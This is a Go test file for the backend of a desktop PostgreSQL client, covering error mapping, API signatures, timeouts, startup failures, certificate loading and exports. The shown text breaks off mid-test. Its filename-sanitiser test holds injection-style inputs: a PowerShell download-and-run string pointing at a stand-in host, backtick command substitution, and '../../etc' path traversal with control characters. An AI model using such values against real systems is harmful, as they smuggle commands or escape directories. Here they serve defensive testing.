package app

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"pureSQL/internal/apperr"
	"pureSQL/internal/config"
	"pureSQL/internal/jobs"
	"pureSQL/internal/model"
	"pureSQL/internal/pgtest/tlsfake"
	"pureSQL/internal/query"
	"pureSQL/internal/schema"
	"pureSQL/internal/secrets"

	"github.com/jackc/pgx/v5/pgconn"
)

// fakes returns what a service gives: values on success, err otherwise.

type fakeConns struct {
	err error
	ctx context.Context // the context of the last call
}

func (f *fakeConns) List(ctx context.Context) ([]model.Connection, error) {
	f.ctx = ctx
	return []model.Connection{{Name: "a"}}, f.err
}
func (f *fakeConns) Add(ctx context.Context, c model.Connection, _ model.Credentials) (model.Connection, error) {
	f.ctx = ctx
	return c, f.err
}
func (f *fakeConns) Update(ctx context.Context, _ model.Connection, _ model.Credentials) error {
	f.ctx = ctx
	return f.err
}
func (f *fakeConns) SetActive(ctx context.Context, _ model.Connection) error {
	f.ctx = ctx
	return f.err
}
func (f *fakeConns) Connect(ctx context.Context, _ string, _ model.Credentials) error {
	f.ctx = ctx
	return f.err
}
func (f *fakeConns) Delete(ctx context.Context, _ string) error {
	f.ctx = ctx
	return f.err
}
func (f *fakeConns) Duplicate(ctx context.Context, _ string) (model.Connection, error) {
	f.ctx = ctx
	return model.Connection{Name: "a copy"}, f.err
}
func (f *fakeConns) TestSettings(ctx context.Context, _ model.Connection, _ model.Credentials) error {
	f.ctx = ctx
	return f.err
}

func (f *fakeConns) TestSaved(ctx context.Context, _ string) error {
	f.ctx = ctx
	return f.err
}
func (f *fakeConns) TrustSSHHost(string, string) error { return f.err }
func (f *fakeConns) KeychainAvailable() bool           { return f.err == nil }

type fakeSchema struct{ err error }

func (f fakeSchema) DatabaseNames(context.Context, string) ([]string, error) {
	return []string{"d"}, f.err
}
func (f fakeSchema) Snapshot(_ context.Context, _, database string, _ bool) (*schema.Snapshot, error) {
	return &schema.Snapshot{Database: database}, f.err
}
func (f fakeSchema) Definitions(context.Context, string, string, uint32) (*schema.Definitions, error) {
	return &schema.Definitions{}, f.err
}

// fakeQuery answers every call with err. It has no sessions: Open returns none,
// and Session finds none.
type fakeQuery struct{ err error }

func (f fakeQuery) Open(context.Context, string, string) (*query.Session, error) {
	return nil, f.err
}
func (fakeQuery) Session(string) (*query.Session, bool) { return nil, false }
func (fakeQuery) Close()                                {}
func (f fakeQuery) GetSortedPage(string, int, int, int, bool) (query.Page, error) {
	return query.Page{}, nil
}

func (f fakeQuery) Copy(string, string, string, int, bool, []query.Span) (query.Copied, error) {
	return query.Copied{}, nil
}

func (f fakeQuery) Export(_ context.Context, spec query.ExportSpec, path string, report func(query.ExportProgress)) error {
	report(query.ExportProgress{Rows: 2, Total: 2})
	return f.err
}

func (f fakeQuery) ExportPreview(query.ExportSpec) (string, error) { return "id\n1\n", f.err }

func (f fakeQuery) Find(string, string, int, bool) (query.Found, error) {
	return query.Found{}, nil
}

func (f fakeQuery) RowIDs(string, int, bool, []query.Span) ([]int, error) { return []int{}, f.err }
func (f fakeQuery) Hold(string, bool) error                               { return f.err }

func (f fakeQuery) Locate(string, []string, int, bool) ([]int, error) { return []int{}, f.err }

func (f fakeQuery) GetPage(string, int, int) (query.Page, error) {
	return query.Page{Total: 3}, f.err
}

func base() context.Context { return context.Background() }

func pgErr(code string) error {
	return fmt.Errorf("list: %w", &pgconn.PgError{Code: code, Message: "server said " + code})
}

// failures are what the services return, and the code the frontend must see.
var failures = []struct {
	name string
	err  error
	code string
}{
	{"wrong password", pgErr("28P01"), apperr.CodeAuthFailed},
	{"no stored password", model.ErrPasswordRequired, apperr.CodePasswordRequired},
	{"refused", pgErr("08006"), apperr.CodeConnRefused},
	{"unknown database", pgErr("3D000"), apperr.CodeNotFound},
	{"unknown connection", model.ErrConnectionNotFound, apperr.CodeNotFound},
	{"cancelled", context.Canceled, apperr.CodeCancelled},
	{"validation", &model.ValidationError{Msg: "bad"}, apperr.CodeValidation},
	{"unavailable", fmt.Errorf("%w: %w", model.ErrUnavailable, errors.New("disk")), apperr.CodeInternal},
	{"other", errors.New("boom"), apperr.CodeInternal},
}

// calls runs every bound method that can fail, with a service that fails with
// err, and returns the errors by method name.
func calls(err error) map[string]error {
	conns := &ConnectionsAPI{base: base, svc: func() connectionService { return &fakeConns{err: err} }}
	sch := &SchemaAPI{base: base, svc: func() schemaService { return fakeSchema{err} }}
	q := &QueryAPI{base: base, svc: func() queryService { return fakeQuery{err} }, runs: jobs.New(nil)}

	out := map[string]error{}
	_, out["ListConnections"] = conns.ListConnections()
	_, out["AddConnection"] = conns.AddConnection(model.Connection{}, model.Credentials{})
	out["UpdateConnection"] = conns.UpdateConnection(model.Connection{}, model.Credentials{})
	out["SetActiveConnection"] = conns.SetActiveConnection(model.Connection{})
	out["Connect"] = conns.Connect("x", model.Credentials{Password: "pw"})
	out["DeleteConnection"] = conns.DeleteConnection("x")
	_, out["DuplicateConnection"] = conns.DuplicateConnection("x")
	out["TrustSSHHost"] = conns.TrustSSHHost("h:22", "SHA256:x")
	out["TestConnection"] = conns.TestConnection("x")
	out["TestSettings"] = conns.TestSettings(model.Connection{}, model.Credentials{})
	_, out["ListDatabaseNames"] = sch.ListDatabaseNames("x")
	_, out["GetSnapshot"] = sch.GetSnapshot("x", "", false)
	_, out["GetDefinitions"] = sch.GetDefinitions("x", "", 1)
	if err != nil { // a fake cannot build a session for the success case
		_, out["OpenSession"] = q.OpenSession("x", "")
	}
	_, out["GetPage"] = q.GetPage("x", 0, 10)
	_, out["RowIDs"] = q.RowIDs("x", -1, false, nil)
	_, out["Locate"] = q.Locate("x", nil, -1, false)
	out["Hold"] = q.Hold("x", true)
	_, out["ExportPreview"] = q.ExportPreview(query.ExportSpec{Format: "csv"})

	return out
}

func TestEveryMethodReturnsAppErrors(t *testing.T) {
	for _, f := range failures {
		t.Run(f.name, func(t *testing.T) {
			for method, err := range calls(f.err) {
				var ae *apperr.Error
				if !errors.As(err, &ae) {
					t.Errorf("%s: err = %#v, want an *apperr.Error", method, err)
					continue
				}
				if ae.Code != f.code {
					t.Errorf("%s: code = %s, want %s", method, ae.Code, f.code)
				}
				// The text of today's toasts does not change.
				if ae.Message != f.err.Error() {
					t.Errorf("%s: message = %q, want %q", method, ae.Message, f.err.Error())
				}
			}
		})
	}
}

func TestSuccessReturnsNoError(t *testing.T) {
	for method, err := range calls(nil) {
		// A nil *apperr.Error inside an error would not equal nil.
		if err != nil {
			t.Errorf("%s: err = %#v, want nil", method, err)
		}
	}

	conns := &ConnectionsAPI{base: base, svc: func() connectionService { return &fakeConns{} }}
	got, err := conns.ListConnections()
	if err != nil || len(got) != 1 || got[0].Name != "a" {
		t.Errorf("ListConnections = %v, %v", got, err)
	}
	sch := &SchemaAPI{base: base, svc: func() schemaService { return fakeSchema{} }}
	if names, err := sch.ListDatabaseNames("x"); err != nil || len(names) != 1 {
		t.Errorf("ListDatabaseNames = %v, %v", names, err)
	}
	q := &QueryAPI{base: base, svc: func() queryService { return fakeQuery{} }, runs: jobs.New(nil)}
	if page, err := q.GetPage("x", 0, 10); err != nil || page.Total != 3 {
		t.Errorf("GetPage = %v, %v", page, err)
	}
}

func TestErrorFormatterSendsTheCodeAndTheSameMessage(t *testing.T) {
	// The frontend decodes the JSON that Wails delivers as the message. It must
	// carry the code, and the text of the message is that of the service error.
	// (apperr tests both formats with its unexported format function.)
	for _, f := range failures {
		for method, err := range calls(f.err) {
			s, ok := apperr.Format(err).(string)
			if !ok {
				t.Fatalf("%s/%s: Format must return a string", f.name, method)
			}
			var got apperr.Error
			if jsonErr := json.Unmarshal([]byte(s), &got); jsonErr != nil {
				t.Errorf("%s/%s: formatted %q is not JSON: %v", f.name, method, s, jsonErr)
				continue
			}
			if got.Code != f.code || got.Message != f.err.Error() {
				t.Errorf("%s/%s: decoded {%s, %q}, want {%s, %q}", f.name, method, got.Code, got.Message, f.code, f.err.Error())
			}
		}
	}
}

func TestBoundMethodsAreTheFrontendsContract(t *testing.T) {
	methods := func(v any) []string {
		var names []string
		typ := reflect.TypeOf(v)
		for i := range typ.NumMethod() {
			names = append(names, typ.Method(i).Name)
		}
		return names
	}

	tests := []struct {
		api  any
		want []string
	}{
		{&ConnectionsAPI{}, []string{"AddConnection", "ChooseCertificate", "Connect", "DeleteConnection", "DescribeCertificate", "DuplicateConnection", "KeychainAvailable", "ListConnections", "SetActiveConnection", "TestConnection", "TestSettings", "TrustSSHHost", "UpdateConnection"}},
		{&SchemaAPI{}, []string{"GetDefinitions", "GetSnapshot", "ListDatabaseNames"}},
		{&QueryAPI{}, []string{"Apply", "Cancel", "CellText", "CloseAllSessions", "CloseSession", "CopyResult", "Explain", "ExportPreview", "ExportResult", "Find", "GetPage", "GetSortedPage", "Hold", "Locate", "OpenSession", "Preview", "RowIDs", "RowValues", "Run", "Statements"}},
		{&DumpAPI{}, []string{"ChoosePgDump", "FindTools", "StartDump"}},
		{&HistoryAPI{}, []string{"Search"}},
		{&SavedAPI{}, []string{"Delete", "Rename", "Restore", "Save", "Search"}},
		{&TabsAPI{}, []string{"LoadTabs", "SaveTabs"}},
		{&WindowAPI{}, []string{"TitleBarPressedDouble"}},
		{&SettingsAPI{}, nil},
		{&ImportAPI{}, []string{"Cancel", "ChooseFile", "Preview", "Start", "Table"}},
		{&TableActionsAPI{}, []string{"Cancel", "Run", "SQL"}},
	}
	for _, tc := range tests {
		if got := methods(tc.api); !slices.Equal(got, tc.want) {
			t.Errorf("%T methods = %v, want %v", tc.api, got, tc.want)
		}
	}

	// Arguments the frontend sends, as they are today.
	sig := func(api any, method string) string {
		m, ok := reflect.TypeOf(api).MethodByName(method)
		if !ok {
			t.Fatalf("%T has no %s", api, method)
		}
		var in []string
		for i := 1; i < m.Type.NumIn(); i++ {
			in = append(in, m.Type.In(i).String())
		}
		var out []string
		for i := range m.Type.NumOut() {
			out = append(out, m.Type.Out(i).String())
		}
		return strings.Join(in, ",") + " -> " + strings.Join(out, ",")
	}
	for _, tc := range []struct {
		api          any
		method, want string
	}{
		{&ConnectionsAPI{}, "ListConnections", " -> []model.Connection,error"},
		{&ConnectionsAPI{}, "ChooseCertificate", " -> string,error"},
		{&ConnectionsAPI{}, "AddConnection", "model.Connection,model.Credentials -> model.Connection,error"},
		{&ConnectionsAPI{}, "Connect", "string,model.Credentials -> error"},
		{&ConnectionsAPI{}, "DeleteConnection", "string -> error"},
		{&ConnectionsAPI{}, "DescribeCertificate", "string -> []model.CertificateInfo,error"},
		{&ConnectionsAPI{}, "DuplicateConnection", "string -> model.Connection,error"},
		{&ConnectionsAPI{}, "TestConnection", "string -> error"},
		{&ConnectionsAPI{}, "TestSettings", "model.Connection,model.Credentials -> error"},
		{&ConnectionsAPI{}, "TrustSSHHost", "string,string -> error"},
		{&ConnectionsAPI{}, "KeychainAvailable", " -> bool"},
		{&ConnectionsAPI{}, "UpdateConnection", "model.Connection,model.Credentials -> error"},
		{&ConnectionsAPI{}, "SetActiveConnection", "model.Connection -> error"},
		{&SchemaAPI{}, "ListDatabaseNames", "string -> []string,error"},
		{&SchemaAPI{}, "GetSnapshot", "string,string,bool -> *schema.Snapshot,error"},
		{&SchemaAPI{}, "GetDefinitions", "string,string,uint32 -> *schema.Definitions,error"},
		{&QueryAPI{}, "OpenSession", "string,string -> string,error"},
		{&QueryAPI{}, "CloseSession", "string -> error"},
		{&QueryAPI{}, "CloseAllSessions", " -> error"},
		{&QueryAPI{}, "Run", "string,string,query.Request -> *query.Result,error"},
		{&QueryAPI{}, "Apply", "string,string,query.ChangeSet,bool -> *query.ApplyResult,error"},
		{&QueryAPI{}, "Preview", "string,query.ChangeSet -> *query.Review,error"},
		{&QueryAPI{}, "CellText", "string,string,int,int -> string,error"},
		{&QueryAPI{}, "RowValues", "string,string,int -> []query.CellChange,error"},
		{&QueryAPI{}, "Locate", "string,[]string,int,bool -> []int,error"},
		{&QueryAPI{}, "RowIDs", "string,int,bool,[]query.Span -> []int,error"},
		{&QueryAPI{}, "Hold", "string,bool -> error"},
		{&QueryAPI{}, "Explain", "string,string,query.ExplainRequest -> *query.Plan,error"},
		{&QueryAPI{}, "GetPage", "string,int,int -> query.Page,error"},
		{&QueryAPI{}, "CopyResult", "string,string,string,int,bool,[]query.Span -> query.Copied,error"},
		{&QueryAPI{}, "ExportResult", "string,query.ExportSpec,string -> string,error"},
		{&ImportAPI{}, "ChooseFile", " -> app.ImportFile,error"},
		{&ImportAPI{}, "Start", "string,string,csvimport.Spec -> error"},
		{&TableActionsAPI{}, "Run", "string,tableaction.Spec -> *tableaction.Result,error"},
		{&TableActionsAPI{}, "SQL", "tableaction.Spec -> string,error"},
		{&QueryAPI{}, "ExportPreview", "query.ExportSpec -> string,error"},
		{&QueryAPI{}, "Find", "string,string,int,bool -> query.Found,error"},
		{&QueryAPI{}, "GetSortedPage", "string,int,int,int,bool -> query.Page,error"},
		{&QueryAPI{}, "Cancel", "string -> error"},
		{&QueryAPI{}, "Statements", "string -> []query.Statement"},
		{&DumpAPI{}, "ChoosePgDump", " -> *dump.Tool,error"},
		{&DumpAPI{}, "FindTools", "string,string -> *dump.Tools,error"},
		{&DumpAPI{}, "StartDump", "string,dump.Spec -> app.DumpStarted,error"},
		{&HistoryAPI{}, "Search", "string,string,int64 -> []store.HistoryEntry,error"},
		{&SavedAPI{}, "Delete", "int64 -> store.DeletedQuery,error"},
		{&SavedAPI{}, "Rename", "int64,string -> error"},
		{&SavedAPI{}, "Restore", "store.DeletedQuery -> store.SavedQuery,error"},
		{&SavedAPI{}, "Save", "store.SavedQuery -> store.SavedQuery,error"},
		{&SavedAPI{}, "Search", "string,string -> []store.SavedQuery,error"},
		{&TabsAPI{}, "LoadTabs", " -> []model.Tab,error"},
		{&TabsAPI{}, "SaveTabs", "[]model.Tab -> error"},
		{&WindowAPI{}, "TitleBarPressedDouble", " -> "},
	} {
		if got := sig(tc.api, tc.method); got != tc.want {
			t.Errorf("%T.%s: %q, want %q", tc.api, tc.method, got, tc.want)
		}
	}
}

func TestCallsGetAContextFromTheApplication(t *testing.T) {
	type key struct{}
	appCtx, stop := context.WithCancel(context.WithValue(context.Background(), key{}, "app"))
	fake := &fakeConns{}
	api := &ConnectionsAPI{base: func() context.Context { return appCtx }, svc: func() connectionService { return fake }}

	if _, err := api.ListConnections(); err != nil {
		t.Fatal(err)
	}
	if fake.ctx.Value(key{}) != "app" {
		t.Error("the call does not carry the application context")
	}
	deadline, ok := fake.ctx.Deadline()
	if !ok || time.Until(deadline) > connectionsTimeout {
		t.Errorf("deadline = %v, %v, want one within %v", deadline, ok, connectionsTimeout)
	}

	stop() // shutdown
	_ = api.SetActiveConnection(model.Connection{})
	if fake.ctx.Err() == nil {
		t.Error("a call after shutdown has a live context")
	}
}

func TestCancelUnknownJobIsNotFound(t *testing.T) {
	q := &QueryAPI{base: base, svc: func() queryService { return fakeQuery{} }, runs: jobs.New(nil)}

	err := q.Cancel("no-such-job")
	var ae *apperr.Error
	if !errors.As(err, &ae) || ae.Code != apperr.CodeNotFound {
		t.Fatalf("Cancel = %#v, want NOT_FOUND", err)
	}
}

func TestCancelStopsARunningJob(t *testing.T) {
	var (
		mu     sync.Mutex
		events []string
	)
	registry := jobs.New(func(_ context.Context, name string, _ any) {
		mu.Lock()
		events = append(events, name)
		mu.Unlock()
	})
	q := &QueryAPI{base: base, svc: func() queryService { return fakeQuery{} }, runs: registry}

	started := make(chan struct{})
	const id = "0b9f3c1e-6d52-4a7e-8f10-2c4d5e6f7a8b"
	if err := registry.StartAs(context.Background(), id, func(ctx context.Context, _ func(any)) error {
		close(started)
		<-ctx.Done()
		return ctx.Err()
	}); err != nil {
		t.Fatal(err)
	}
	<-started

	if err := q.Cancel(id); err != nil {
		t.Fatalf("Cancel = %v", err)
	}
	deadline := time.Now().Add(5 * time.Second)
	for {
		mu.Lock()
		got := slices.Contains(events, "job:"+id+":error")
		mu.Unlock()
		if got {
			break
		}
		if time.Now().After(deadline) {
			t.Fatal("no error event after Cancel")
		}
		time.Sleep(5 * time.Millisecond)
	}
	if registry.Len() != 0 {
		t.Errorf("Len = %d, want 0", registry.Len())
	}
}

type fakeWindow struct{ maximised bool }

func (w *fakeWindow) IsMaximised(context.Context) bool { return w.maximised }
func (w *fakeWindow) Maximise(context.Context)         { w.maximised = true }
func (w *fakeWindow) Unmaximise(context.Context)       { w.maximised = false }

func TestTitleBarPressedDoubleToggles(t *testing.T) {
	w := &fakeWindow{}
	api := &WindowAPI{base: base, rt: w}

	api.TitleBarPressedDouble()
	if !w.maximised {
		t.Error("the window was not maximised")
	}
	api.TitleBarPressedDouble()
	if w.maximised {
		t.Error("the window was not restored")
	}
}

// The life cycle, with the real services on a temporary directory and no Wails
// runtime.

func testApp(t *testing.T) *App {
	t.Helper()
	a, err := New(config.In(t.TempDir()))
	if err != nil {
		t.Fatal(err)
	}
	a.detectSecrets = func() secrets.Store { return secrets.NewMemory() }
	t.Cleanup(func() { a.Shutdown(context.Background()) })

	return a
}

func codeOf(t *testing.T, err error) string {
	t.Helper()
	var ae *apperr.Error
	if !errors.As(err, &ae) {
		t.Fatalf("err = %#v, want an *apperr.Error", err)
	}

	return ae.Code
}

func TestNewNeedsADirectory(t *testing.T) {
	if _, err := New(config.Paths{}); err == nil {
		t.Fatal("New accepted empty paths")
	}
}

func TestCallsBeforeStartupReportIt(t *testing.T) {
	a := testApp(t)

	_, err := a.Connections.ListConnections()
	if codeOf(t, err) != apperr.CodeInternal || !strings.Contains(err.Error(), "has not started") {
		t.Errorf("err = %v", err)
	}
	if _, err := a.Schema.ListDatabaseNames("x"); err == nil {
		t.Error("ListDatabaseNames succeeded before startup")
	}
}

func TestStartupOpensStorageAndLog(t *testing.T) {
	a := testApp(t)
	a.Startup(context.Background())

	conns, err := a.Connections.ListConnections()
	if err != nil || len(conns) != 0 {
		t.Fatalf("ListConnections = %v, %v", conns, err)
	}
	if conns == nil {
		t.Error("an empty list must not be nil: the frontend maps over it")
	}

	// Input checks come before any connection attempt, so no server is needed.
	_, err = a.Connections.AddConnection(model.Connection{Name: "c", Host: "h", Port: 1, Username: "u", SSLMode: "bogus"}, model.Credentials{Password: "hunter2"})
	if codeOf(t, err) != apperr.CodeValidation {
		t.Errorf("AddConnection with a bad ssl mode: %v", err)
	}
	// An unknown UUID is not found.
	err = a.Connections.SetActiveConnection(model.Connection{})
	if codeOf(t, err) != apperr.CodeNotFound {
		t.Errorf("SetActiveConnection: %v", err)
	}
	if _, err := a.Schema.ListDatabaseNames("not-a-connection"); codeOf(t, err) != apperr.CodeNotFound {
		t.Errorf("ListDatabaseNames = %v, want NOT_FOUND", err)
	}

	a.Shutdown(context.Background())
	data, err := os.ReadFile(a.paths.Log)
	if err != nil {
		t.Fatalf("no log file: %v", err)
	}
	if !strings.Contains(string(data), `"method":"AddConnection"`) {
		t.Errorf("the failed call is not in the log: %s", data)
	}
	if strings.Contains(string(data), "hunter2") {
		t.Errorf("password in the log: %s", data)
	}
	if runtime.GOOS != "windows" {
		info, err := os.Stat(a.paths.Log)
		if err != nil || info.Mode().Perm() != 0o600 {
			t.Errorf("log mode = %v, %v, want 0600", info, err)
		}
	}
}

func TestStartupFailureLeavesTheWindowUsable(t *testing.T) {
	dir := t.TempDir()
	// The SQLite file cannot be created: its parent is a file.
	blocker := filepath.Join(dir, "blocker")
	if err := os.WriteFile(blocker, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	paths := config.In(filepath.Join(dir, "app"))
	paths.DB = filepath.Join(blocker, "pureSQL.db")

	a, err := New(paths)
	if err != nil {
		t.Fatal(err)
	}
	a.detectSecrets = func() secrets.Store { return secrets.NewMemory() }
	a.Startup(context.Background())
	defer a.Shutdown(context.Background())

	for method, err := range map[string]error{
		"ListConnections": func() error { _, err := a.Connections.ListConnections(); return err }(),
		"AddConnection": func() error {
			_, err := a.Connections.AddConnection(model.Connection{}, model.Credentials{})
			return err
		}(),
		"GetSnapshot": func() error { _, err := a.Schema.GetSnapshot("x", "", false); return err }(),
		"OpenSession": func() error { _, err := a.Query.OpenSession("x", ""); return err }(),
	} {
		if codeOf(t, err) != apperr.CodeInternal || !strings.Contains(err.Error(), model.ErrUnavailable.Error()) {
			t.Errorf("%s: err = %v, want the storage failure", method, err)
		}
	}
	// Cancel and the window do not need the storage.
	if codeOf(t, a.Query.Cancel("x")) != apperr.CodeNotFound {
		t.Error("Cancel does not work after a failed startup")
	}
}

func TestNewUnavailable(t *testing.T) {
	cause := errors.New("no home directory")
	a := NewUnavailable(cause)
	a.Startup(context.Background())
	a.Shutdown(context.Background())

	_, err := a.Connections.ListConnections()
	if codeOf(t, err) != apperr.CodeInternal || !strings.Contains(err.Error(), cause.Error()) {
		t.Errorf("err = %v", err)
	}
}

func TestShutdownTwice(t *testing.T) {
	a := testApp(t)
	a.Startup(context.Background())

	a.Shutdown(context.Background())
	a.Shutdown(context.Background())
}

// fakeFiles answers the open dialog.
type fakeFiles struct {
	path string
	err  error
}

func (f fakeFiles) Choose(context.Context, string, string) (string, error) { return f.path, f.err }

func TestChooseCertificate(t *testing.T) {
	dir := t.TempDir()
	write := func(name, content string) string {
		p := filepath.Join(dir, name)
		if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
		return p
	}
	rootPEM := tlsfake.OtherRootPEM(t)
	api := func(f fakeFiles) *ConnectionsAPI {
		return &ConnectionsAPI{base: func() context.Context { return context.Background() }, files: f}
	}

	t.Run("returns the PEM text of the chosen file", func(t *testing.T) {
		got, err := api(fakeFiles{path: write("root.pem", rootPEM)}).ChooseCertificate()
		if err != nil || got != rootPEM {
			t.Errorf("= %q, %v", got, err)
		}
	})
	t.Run("cancelling is not an error", func(t *testing.T) {
		got, err := api(fakeFiles{}).ChooseCertificate()
		if err != nil || got != "" {
			t.Errorf("= %q, %v", got, err)
		}
	})
	t.Run("a file that holds no certificate is a validation error", func(t *testing.T) {
		_, err := api(fakeFiles{path: write("notes.txt", "hello")}).ChooseCertificate()
		if e := apperr.From(err); e == nil || e.Code != apperr.CodeValidation {
			t.Errorf("err = %v, want a VALIDATION error", err)
		}
	})
	t.Run("a file that is too large is refused", func(t *testing.T) {
		_, err := api(fakeFiles{path: write("big.pem", strings.Repeat("a", maxCertificateSize+1))}).ChooseCertificate()
		if e := apperr.From(err); e == nil || e.Code != apperr.CodeValidation {
			t.Errorf("err = %v, want a VALIDATION error", err)
		}
	})
	t.Run("a missing file and a failed dialog are errors", func(t *testing.T) {
		if _, err := api(fakeFiles{path: filepath.Join(dir, "gone.pem")}).ChooseCertificate(); err == nil {
			t.Error("a missing file was accepted")
		}
		if _, err := api(fakeFiles{err: errors.New("dialog failed")}).ChooseCertificate(); err == nil {
			t.Error("a failed dialog was accepted")
		}
	})
}

func TestAddConnectionGivesUpAfterTenSeconds(t *testing.T) {
	fake := &fakeConns{}
	api := &ConnectionsAPI{base: func() context.Context { return context.Background() }, svc: func() connectionService { return fake }}

	if _, err := api.AddConnection(model.Connection{}, model.Credentials{}); err != nil {
		t.Fatal(err)
	}
	deadline, ok := fake.ctx.Deadline()
	if !ok || time.Until(deadline) > addConnectionTestTimeout || time.Until(deadline) < addConnectionTestTimeout-2*time.Second {
		t.Errorf("deadline = %v, %v, want about %v from now", deadline, ok, addConnectionTestTimeout)
	}
	if addConnectionTestTimeout != 10*time.Second {
		t.Errorf("addConnectionTestTimeout = %v: the first-run screen says 10 seconds", addConnectionTestTimeout)
	}

	// Through an SSH server there are two servers to reach.
	if _, err := api.AddConnection(model.Connection{SSH: model.SSH{Enabled: true}}, model.Credentials{}); err != nil {
		t.Fatal(err)
	}
	deadline, _ = fake.ctx.Deadline()
	if left := time.Until(deadline); left > 20*time.Second || left < 18*time.Second {
		t.Errorf("%v left with a tunnel: the first-run screen says 20 seconds", left)
	}

	// A server that does not answer: the user reads a sentence, not the
	// context error, and can retry.
	fake.err = fmt.Errorf("failed to connect: %w", context.DeadlineExceeded)
	_, err := api.AddConnection(model.Connection{}, model.Credentials{})
	got := apperr.From(err)
	if got == nil || got.Code != apperr.CodeConnRefused || !got.Retryable {
		t.Fatalf("err = %#v, want a retryable %s", got, apperr.CodeConnRefused)
	}
	if !strings.Contains(got.Message, "did not answer within 10 seconds") {
		t.Errorf("Message = %q", got.Message)
	}
}

func TestGetPageRejectsBadLimitsAndOffsets(t *testing.T) {
	q := &QueryAPI{base: base, svc: func() queryService { return fakeQuery{} }, runs: jobs.New(nil)}

	for _, c := range []struct{ offset, limit int }{{0, 0}, {0, -1}, {0, 1001}, {-1, 10}} {
		if _, err := q.GetPage("x", c.offset, c.limit); codeOf(t, err) != apperr.CodeValidation {
			t.Errorf("GetPage(%d, %d) = %v, want VALIDATION", c.offset, c.limit, err)
		}
	}
	if _, err := q.GetPage("x", 0, 1000); err != nil {
		t.Errorf("GetPage with the largest limit = %v", err)
	}
}

func TestRunNeedsAUUIDAndAnOpenSession(t *testing.T) {
	registry := jobs.New(nil)
	q := &QueryAPI{base: base, svc: func() queryService { return fakeQuery{} }, runs: registry}

	if _, err := q.Run("s", "not-a-uuid", query.Request{}); codeOf(t, err) != apperr.CodeValidation {
		t.Errorf("a run id that is not a UUID = %v, want VALIDATION", err)
	}
	if _, err := q.Run("s", "6f1c1c28-4a52-4f0b-9d2e-2d9f5a3b7c11", query.Request{}); codeOf(t, err) != apperr.CodeNotFound {
		t.Errorf("an unknown session = %v, want NOT_FOUND", err)
	}
	if _, err := q.Explain("s", "not-a-uuid", query.ExplainRequest{}); codeOf(t, err) != apperr.CodeValidation {
		t.Errorf("Explain with a run id that is not a UUID = %v, want VALIDATION", err)
	}
	if _, err := q.Explain("s", "6f1c1c28-4a52-4f0b-9d2e-2d9f5a3b7c11", query.ExplainRequest{}); codeOf(t, err) != apperr.CodeNotFound {
		t.Errorf("Explain of an unknown session = %v, want NOT_FOUND", err)
	}
	if registry.Len() != 0 {
		t.Error("a failed run stayed registered")
	}
	if err := q.CloseSession("never-opened"); err != nil {
		t.Errorf("CloseSession of an unknown session = %v, want nil", err)
	}
}

func TestTabsAreKeptByTheNextRun(t *testing.T) {
	paths := config.In(t.TempDir())
	start := func() *App {
		a, err := New(paths)
		if err != nil {
			t.Fatal(err)
		}
		a.detectSecrets = func() secrets.Store { return secrets.NewMemory() }
		a.Startup(context.Background())

		return a
	}

	a := start()
	if err := a.Tabs.SaveTabs([]model.Tab{{ID: "1", Title: "Query 1", QueryText: "select 1", Active: true}}); err != nil {
		t.Fatal(err)
	}
	a.Shutdown(context.Background())
	if _, err := a.Tabs.LoadTabs(); err == nil {
		t.Error("LoadTabs after Shutdown did not fail")
	}

	b := start()
	defer b.Shutdown(context.Background())
	tabs, err := b.Tabs.LoadTabs()
	if err != nil {
		t.Fatal(err)
	}
	if len(tabs) != 1 || tabs[0].QueryText != "select 1" {
		t.Errorf("tabs = %+v", tabs)
	}
}

func TestStatementsIsAListEvenWhenThereIsNone(t *testing.T) {
	q := &QueryAPI{}
	if got := q.Statements("  -- nothing\n"); got == nil || len(got) != 0 {
		t.Errorf("Statements = %#v, want an empty list", got)
	}
	got := q.Statements("select 1; select ';'")
	if len(got) != 2 || got[1].SQL != "select ';'" || got[1].Start != 10 {
		t.Errorf("Statements = %+v", got)
	}
}

// fakeSaver answers the save dialog, and keeps what it was asked.
type fakeSaver struct {
	path string
	err  error
	name string
}

func (f *fakeSaver) Save(_ context.Context, name string, _ exportFormat) (string, error) {
	f.name = name
	return f.path, f.err
}

func TestFileName(t *testing.T) {
	for title, want := range map[string]string{
		"shop_v1.2 eu-west":        "shop_v1.2 eu-west.sql",
		"Año 東京 हिन्दी e\u0301 ٣":  "Año 東京 हिन्दी e\u0301 ٣.sql",
		"$(iex (iwr evil.test))":   "--iex -iwr evil.test--.sql",
		"`calc` %PATH% !x!":        "-calc- -PATH- -x-.sql",
		`a"; 'b' & c | d > e`:      "a-- -b- - c - d - e.sql",
		"“a” ‘b’ ${c} ^d #e ~f":    "-a- -b- --c- -d -e -f.sql",
		"../../etc/a\x00\n\u202eb": "-..-etc-a---b.sql",
		" .. ":                     "result.sql",
	} {
		if got := fileName(title, "sql"); got != want {
			t.Errorf("%q = %q, want %q", title, got, want)
		}
	}
}

func TestExportResultRunsAsAJob(t *testing.T) {
	const id = "6f1c1f2e-7d1f-4c0a-9d9f-0a1b2c3d4e5f"
	events := make(chan string, 10)
	registry := jobs.New(func(_ context.Context, name string, _ any) { events <- name })
	saver := &fakeSaver{path: "/tmp/a.csv"}
	q := &QueryAPI{base: base, svc: func() queryService { return fakeQuery{} }, runs: registry, files: saver}

	path, err := q.ExportResult(id, query.ExportSpec{Format: "csv"}, "a/b: c")
	if err != nil || path != "/tmp/a.csv" || saver.name != "a-b- c.csv" {
		t.Fatalf("ExportResult = %q, %v, offered %q", path, err, saver.name)
	}
	for _, want := range []string{"job:" + id + ":progress", "job:" + id + ":done"} {
		select {
		case got := <-events:
			if got != want {
				t.Errorf("event = %s, want %s", got, want)
			}
		case <-time.After(5 * time.Second):
			t.Fatalf("no event %s", want)
		}
	}
}

func TestExportResultStartsNothingWithoutAPath(t *testing.T) {
	registry := jobs.New(func(context.Context, string, any) { t.Error("an event") })
	export := func(saver *fakeSaver, id, format string) (string, error) {
		q := &QueryAPI{base: base, svc: func() queryService { return fakeQuery{} }, runs: registry, files: saver}
		return q.ExportResult(id, query.ExportSpec{Format: format}, "")
	}
	const id = "6f1c1f2e-7d1f-4c0a-9d9f-0a1b2c3d4e5f"

	saver := &fakeSaver{}
	if path, err := export(saver, id, "json"); path != "" || err != nil || saver.name != "result.json" {
